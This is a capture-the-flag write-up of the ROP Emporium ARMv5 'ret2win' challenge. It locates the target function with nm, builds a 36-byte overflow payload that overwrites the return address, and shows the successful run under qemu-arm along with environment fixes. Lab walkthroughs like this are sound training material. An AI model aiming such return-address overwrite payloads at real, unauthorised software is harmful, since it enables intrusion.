# ret2win

As I begin the ARMv5 challenges, I've already completed the first seven of their
x86_64 counterparts. One would expect the first few to go quickly, then hit a
snag as I need to piece together gadgets on an architecture I don't know well.

Based on past experience, `ret2win` will probably just require an offset's worth
of garbage bytes followed by the address of a special function. It will be
interesting to see where tools need to be invoked differently.

## Where is `ret2win()`?

Let's try the same `nm` command as the [challenge description](https://ropemporium.com/challenge/ret2win.html).

```sh
$ nm ret2win_armv5 | grep ' t '
00010428 t $a
00010464 t $a
0001039c t $a
00010678 t $a
000103a4 t $a
0001067c t $a
00010488 t $a
000104b4 t $a
000104ec t $a
00010514 t $a
00010518 t $a
00010570 t $a
000105ec t $a
00010614 t $a
00010674 t $a
000103a8 t $a
000103bc t $a
00010458 t $d
00010480 t $d
000104a8 t $d
000104e0 t $d
00010510 t $d
00010560 t $d
000105d8 t $d
0001060c t $d
0001066c t $d
000103b8 t $d
00010464 t call_weak_fn
00010488 t deregister_tm_clones
000104ec t __do_global_dtors_aux
00010514 t frame_dummy
00010570 t pwnme
000104b4 t register_tm_clones
000105ec t ret2win
```

We found the `ret2win` address we wanted: 0x105ec. Even with the `grep` filter, there sure was a lot of `$a` and `$d` cruft to scroll past.

## The Exploit

The challenge description said:

> It's worth confirming this before each challenge but typically you'll need 40
> bytes of garbage to reach the saved return address in the x86_64 binaries, 44
> bytes in the x86 binaries and around 36 bytes in the ARMv5 & MIPS binaries.

Let's live dangerously and just try it. For 36 bytes of junk we'll go with:

```txt
"AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDD"
```

I think ARMv5 is a 32-bit architecture and -- by default -- is little endian.
Thus the address should be arranged like this:

```txt
"\xec\x05\x01\x00"
```

Put it all together and our exploit looks like this:

```sh
$ echo -en "AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDD\xec\x05\x01\x00" | ./ret2win_armv5
bash: ./ret2win_armv5: cannot execute: required file not found
```

Well, there we go! Our first cross-architectural headache. My hunch is that our
problem is trying to run `./ret2win_armv5` directly rather than through
`qemu-arm`. In my host environment, I probably have the `binfmt` setup to do
just that, but we're inside a nix flake shell that I'm still learning to work
with.

### Watch Me Keep Stubbing My Toe :collision: :foot:

```sh
$ echo -en "AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDD\xec\x05\x01\x00" | qemu-arm ./ret2win_armv5
qemu-arm: Could not open '/lib/ld-linux.so.3': No such file or directory
```

```sh
$ file ret2win_armv5
ret2win_armv5: ELF 32-bit LSB executable, ARM, EABI5 version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.3, for GNU/Linux 3.2.0, BuildID[sha1]=a82dade296415721f90684517d0e6259d4ba2905, not stripped
```

```sh
$ checksec ret2win_armv5
[*] '/home/------/rop_emporium_all_challenges/armv5/ret2win_armv5'
    Arch:       arm-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x10000)
    Stripped:   No
```

```sh
$ qemu-user ./ret2win_armv5
bash: qemu-user: command not found
```

```sh
$ qemu-arm ./ret2win_armv5
qemu-arm: Could not open '/lib/ld-linux.so.3': No such file or directory
```

### An Environmental Fix

Appropriate corrections for my `nix` environment were provided by *Gemini*
(Google, 2026). The exploit itself was correct to begin with. It was failing
because: (1) the ARMv7 toolchain I'd temporarily added to the environment was
incompatible with this ARMv5 challenge; and (2) QEMU needed a sysroot, which can
be specified with the `QEMU_LD_PREFIX` enviroment variable.

```sh
$ echo -en "AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDD\xec\x05\x01\x00" | qemu-arm ./ret2win_armv5
ret2win by ROP Emporium
ARMv5

For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffer!
What could possibly go wrong?
You there, may I have your input please? And don't worry about null bytes, we're using read()!

> Thank you!
Well done! Here's your flag:
ROPE{a_placeholder_32byte_flag!}
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
Segmentation fault         (core dumped) echo -en "AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDD\xec\x05\x01\x00" | qemu-arm ./ret2win_armv5
```

## References

- Google. (2026). Gemini (Dec 29 version) [Large language model]. https://gemini.google.com/
